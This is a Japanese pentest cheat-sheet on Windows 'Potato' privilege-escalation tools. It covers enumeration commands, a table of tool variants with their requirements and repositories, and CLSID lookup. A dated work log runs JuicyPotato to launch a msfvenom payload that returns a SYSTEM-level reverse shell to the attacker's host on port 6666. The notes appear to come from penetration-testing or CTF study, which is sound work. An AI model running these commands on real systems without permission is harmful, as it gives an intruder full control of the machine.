# Potato

## 参考
https://jlajara.gitlab.io/Potatoes_Windows_Privesc

## 判断に使う材料

対象のPCで以下を調べる

| 項目 | 調べ方 | 備考 |
|---|---|---|
| OS         | systeminfo   | OS名・バージョン・Build番号 |
| Arch       | systeminfo   | x86 or x64 |
| 権限       | whoami /priv | SeImpersonatePrivilege が Enabled か |
| .NET       | dir C:\Windows\Microsoft.NET\Framework\ | GodPotatoはバージョン依存（NET2/NET35/NET4） |
| PowerShell | powershell -c whoami 2>&1 | 使えない場合の代替手段を考慮 |
| Print Spooler | sc query Spooler | PrintSpooferはこのサービスが必要 |
  
## Potato一覧
  
| Potato | 年 | Arch | 対応OS | 要件 | 備考 | GitHub |
|--------|-----|------|--------|------|------|--------|
| Hot Potato | 2016 | x86/x64 | Win 7/8/10, Server 2008/2012 | SeImpersonate | NBNS spoofing, WPADプロキシが必要 | [URL](https://github.com/foxglovesec/Potato) |
| Rotten Potato | 2016 | x86/x64 | Win 7-10, Server 2008-2016 | SeImpersonate | RPC 135, meterpreter必要。非推奨 | [URL](https://github.com/breenmachine/RottenPotatoNG) |
| Lonely Potato | 2017 | x86/x64 | Win 7-10, Server 2008-2016 | SeImpersonate | Rottenの派生。非推奨 | [URL](https://github.com/decoder-it/lonelypotato) |
| JuicyPotato | 2018 | x64 (x86は別リポ) | Win 7-10, Server 2008-2016 | SeImpersonate | CLSID選定が必要。Win10 1809+/Server 2019+はパッチ済 | [x64](https://github.com/ohpe/juicy-potato) [x86](https://github.com/ivanitlearning/Juicy-Potato-x86) |
| PrintSpoofer | 2020 | x86/x64 | Win 10, Server 2016/2019/2022 | SeImpersonate | Print Spoolerサービスが必要。32bit/64bit別バイナリ | [URL](https://github.com/itm4n/PrintSpoofer) |
| RoguePotato | 2020 | x64 | Win 10 1809+, Server 2019+ | SeImpersonate | 外部マシンのport 135+socat必要 | [URL](https://github.com/antonioCoco/RoguePotato) |
| Sweet Potato | 2020+ | x86/x64 | 幅広い | SeImpersonate | 複数手法の組合せ（PrintSpoofer, EfsRpc等） | [URL](https://github.com/CCob/SweetPotato) |
| GodPotato | 2022+ | Any (.NET依存) | Win 8-11, Server 2012-2022 | SeImpersonate | .NETバージョン別バイナリ（NET2/NET35/NET4） | [URL](https://github.com/BeichenDream/GodPotato) |
| Generic Potato | 2020+ | x64 | 幅広い | SeImpersonate | HTTP/named pipe認証。Print Spooler不要 | [URL](https://github.com/micahvandeusen/GenericPotato) |

## 関連用語

### CLSID
JuicyPotatoで使用。WindowsでグローバルユニークなクラスID
JuicyPotatoでは、デフォルトで、BITSの、`{9B1F122C-2982-4e91-AA8B-E071D54F2A4D}` を使用。

自分で、LocalSystem権限で動いているサービスの、CLSIDを取得する

```bat
:: サービス一覧
wmic service get name,startname | findstr /i localsystem

:: サービスを指定してCLSIDを取得
reg query HKLM\SOFTWARE\Classes\CLSID /s /f <上記のサービス名>
```

```bat
:: CLSIDが使えるかテスト
Juicy.Potato.x86.exe -z -l 1337 -t * -p cmd.exe -c {9B1F122C-2982-4e91-AA8B-E071D54F2A4D}
```

### 作業ログ

#### 2026.09.02
- JuicyPotato
- CLSIDはデフォルトを使用。他を調べたい場合は、[こちら](https://ohpe.it/juicy-potato/CLSID/)。
- リバースシェル内の低権限ユーザーでコマンドで実行
- `shell2.exe` は、msfvenomで、ペイロードを作成（$L）も指定済み。
- コマンドをフルパス指定。
- `-l 6666` はwin側の使われていないポートを指定。

```bat
Juicy.Potato.x86.exe -l 6666 -t * -p C:\wamp\www\shell2.exe -c {9B1F122C-2982-4e91-AA8B-E071D54F2A4D}
```

これで、$L:6666に `nt authority\system` 権限でシェルがリバースされる。

## Tag
potato,win,priv,clsid
